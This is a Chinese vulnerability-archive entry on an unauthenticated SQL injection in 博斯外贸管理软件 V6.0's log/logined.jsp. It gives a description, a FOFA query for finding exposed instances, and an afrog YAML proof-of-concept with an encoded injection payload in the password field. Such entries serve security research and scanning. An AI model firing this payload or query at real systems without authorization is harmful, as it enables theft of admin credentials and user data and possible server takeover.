---
title: 'sibo-v6-logined-sqli: 博斯外贸管理软件V6.0 log/logined.jsp SQL注入'
cve: ''
severity: 高危
type: ''
vendor: ''
product: 博斯外贸管理软件V6.0
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/sibo-v6-logined-sqli.yaml
biupoc_url: https://poc.biu.life/ti/rgTvV6IZu2oc_0RgPt2q0otwGFT7MbgAnvAAcw5DawanLjf2N8EKeaonXV_rxDt927mdEeeDJfd9qzPQjZI71O5EHK5Q5C35YM0B_JTc_NaOtY-yXi-9857lCB6tyPlEgA
references:
- https://github.com/adysec/POC/blob/main/wpoc/%E5%8D%9A%E6%96%AF%E8%BD%AF%E4%BB%B6/%E5%8D%9A%E6%96%AF%E5%A4%96%E8%B4%B8%E7%AE%A1%E7%90%86%E8%BD%AF%E4%BB%B6logined.jsp%E5%AD%98%E5%9C%A8SQL%E6%B3%A8%E5%85%A5%E6%BC%8F%E6%B4%9E.md
- https://blog.csdn.net/2303_77176437/article/details/144758731
- https://cn-sec.com/archives/3564267.html
- https://github.com/adysec/POC/blob/main/wpoc/%E5%8D%9A%E6%96%AF%E8%BD%AF%E4%BB%B6/%E5%8D%9A%E6%96%AF%E5%A4%96%E8%B4%B8%E7%AE%A1%E7%90%86%E8%BD%AF%E4%BB%B6loginednew.jsp%E5%AD%98%E5%9C%A8SQL%E6%B3%A8%E5%85%A5%E6%BC%8F%E6%B4%9E.md
- https://cn-sec.com/archives/3660739.html
- https://mrxn.net/jswz/51boss-crm-module-DCreceiveBox-sqli.html
---

# sibo-v6-logined-sqli: 博斯外贸管理软件V6.0 log/logined.jsp SQL注入

> 数据来源：[BiuPoC](https://poc.biu.life/ti/rgTvV6IZu2oc_0RgPt2q0otwGFT7MbgAnvAAcw5DawanLjf2N8EKeaonXV_rxDt927mdEeeDJfd9qzPQjZI71O5EHK5Q5C35YM0B_JTc_NaOtY-yXi-9857lCB6tyPlEgA) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：博斯外贸管理软件V6.0
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

博斯外贸管理软件V6.0 log/logined.jsp 接口存在SQL注入漏洞，未经身份验证的远程攻击者除了可以利用 SQL 注入漏洞获取数据库中的信息（例如，管理员后台密码、站点的用户个人信息）之外，甚至在高权限的情况可向服务器中写入木马，进一步获取服务器系统权限。fofa: title="欢迎使用 博斯软件"

## PoC

```yaml
id: sibo-v6-logined-sqli

info:
  name: 博斯外贸管理软件V6.0 log/logined.jsp SQL注入
  author: zan8in
  severity: high
  verified: true
  description: |-
    博斯外贸管理软件V6.0 log/logined.jsp 接口存在SQL注入漏洞，未经身份验证的远程攻击者除了可以利用 SQL 注入漏洞获取数据库中的信息（例如，管理员后台密码、站点的用户个人信息）之外，甚至在高权限的情况可向服务器中写入木马，进一步获取服务器系统权限。
    fofa: title="欢迎使用 博斯软件"
  reference:
    - https://mp.weixin.qq.com/s/SP7sWzgFrVmZfINWCqOZIw
  tags: sibo,sqli
  created: 2024/12/31

rules:
  r0:
    request:
      method: POST
      path: /log/logined.jsp
      body: Submit=-1&account=-1&password=1%27+AND+9085+IN+%28SELECT+%28CHAR%28113%29%2BCHAR%28120%29%2BCHAR%28112%29%2BCHAR%28107%29%2BCHAR%28113%29%2B%28SELECT+%28CASE+WHEN+%289085%3D9085%29+THEN+CHAR%2849%29+ELSE+CHAR%2848%29+END%29%29%2BCHAR%28113%29%2BCHAR%28118%29%2BCHAR%28120%29%2BCHAR%28112%29%2BCHAR%28113%29%29%29+AND+%27GSSe%27%3D%27GSSe
    expression: response.status == 200 && response.body.bcontains(b"qxpkq1qvxpq")
expression: r0()
```

独立文件：[`pocs/2025/2025_sibo-v6-logined-sqli-博斯外贸管理软件v6-0-log-logined-jsp-sql注入.yaml`](../../pocs/2025/2025_sibo-v6-logined-sqli-博斯外贸管理软件v6-0-log-logined-jsp-sql注入.yaml)


## 参考链接

- 来源：https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/sibo-v6-logined-sqli.yaml
- https://github.com/adysec/POC/blob/main/wpoc/%E5%8D%9A%E6%96%AF%E8%BD%AF%E4%BB%B6/%E5%8D%9A%E6%96%AF%E5%A4%96%E8%B4%B8%E7%AE%A1%E7%90%86%E8%BD%AF%E4%BB%B6logined.jsp%E5%AD%98%E5%9C%A8SQL%E6%B3%A8%E5%85%A5%E6%BC%8F%E6%B4%9E.md
- https://blog.csdn.net/2303_77176437/article/details/144758731
- https://cn-sec.com/archives/3564267.html
- https://github.com/adysec/POC/blob/main/wpoc/%E5%8D%9A%E6%96%AF%E8%BD%AF%E4%BB%B6/%E5%8D%9A%E6%96%AF%E5%A4%96%E8%B4%B8%E7%AE%A1%E7%90%86%E8%BD%AF%E4%BB%B6loginednew.jsp%E5%AD%98%E5%9C%A8SQL%E6%B3%A8%E5%85%A5%E6%BC%8F%E6%B4%9E.md
- https://cn-sec.com/archives/3660739.html
- https://mrxn.net/jswz/51boss-crm-module-DCreceiveBox-sqli.html
